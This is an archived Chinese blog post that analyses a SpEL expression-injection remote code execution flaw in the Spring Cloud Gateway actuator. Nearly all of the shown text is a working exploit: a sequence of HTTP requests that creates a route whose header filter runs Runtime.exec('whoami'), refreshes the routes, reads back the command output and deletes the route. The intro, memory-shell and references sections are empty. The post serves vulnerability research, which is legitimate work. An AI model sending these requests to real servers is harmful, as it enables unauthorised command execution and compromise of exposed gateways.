---
title: SpringBoot Gateway EL表达式漏洞分析
author: sumsec
blog_name: 像清水一般清澈透明 · SUMSEC
blog_url: https://sumsec.me/
source_url: https://sumsec.me/2022/spring-cloud-gateway-spel-rce-analysis.html
published_at: '2027-01-02'
archived_at: '2027-01-02'
category: 04-vuln-research
tags: []
summary: SummerSec · 安全研究与笔记
license: 版权归原作者所有
content_hash: sha256:afee6d427cce8c6ff77ba6ff2c288d16d0dd18b41233183ede5540a022f280f0
---

> **原文标题**：SpringBoot Gateway EL表达式漏洞分析
> **作者 / 博客**：sumsec（[像清水一般清澈透明 · SUMSEC](https://sumsec.me/)）
> **原文链接**：<https://sumsec.me/2022/spring-cloud-gateway-spel-rce-analysis.html>
> **发布日期**：2027-01-02 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## SpringBoot GatewayEL表达式漏洞分析

### 前言

---

### 漏洞复现

```
POST /actuator/gateway/routes/hacktest HTTP/1.1
Host: 127.0.0.1:8090
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/97.0.4692.71 Safari/537.36
Accept-Encoding: gzip, deflate
Accept: */*
Connection: close
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Content-Type: application/json
Content-Length: 368

{
      "id": "hacktest",
      "filters": [{
        "name": "AddResponseHeader",
        "args": {"name": "Result","value": "#{new java.lang.String(T(org.springframework.util.StreamUtils).copyToByteArray(T(java.lang.Runtime).getRuntime().exec(new String(\"whoami\")).getInputStream()))}"}
        }],
      "uri": "http://example.com",
      "order": 0
}
```

---

```
POST /actuator/gateway/refresh HTTP/1.1
Host: 127.0.0.1:8090
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/97.0.4692.71 Safari/537.36
Accept-Encoding: gzip, deflate
Accept: */*
Connection: close
Content-Type: application/x-www-form-urlencoded
Content-Length: 0
```

```
GET /actuator/gateway/routes/hacktest HTTP/1.1
Host: 127.0.0.1:8090
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/97.0.4692.71 Safari/537.36
Accept-Encoding: gzip, deflate
Accept: */*
Connection: close
Content-Type: application/x-www-form-urlencoded
```

```
DELETE /actuator/gateway/routes/hacktest HTTP/1.1
Host: 127.0.0.1:8090
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/97.0.4692.71 Safari/537.36
Accept-Encoding: gzip, deflate
Accept: */*
Connection: close
Content-Type: application/x-www-form-urlencoded
Content-Length: 0
```

```
POST /actuator/gateway/refresh HTTP/1.1
Host: 127.0.0.1:8090
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/97.0.4692.71 Safari/537.36
Accept-Encoding: gzip, deflate
Accept: */*
Connection: close
Content-Type: application/x-www-form-urlencoded
Content-Length: 0
```

---

内存马：

### 参考
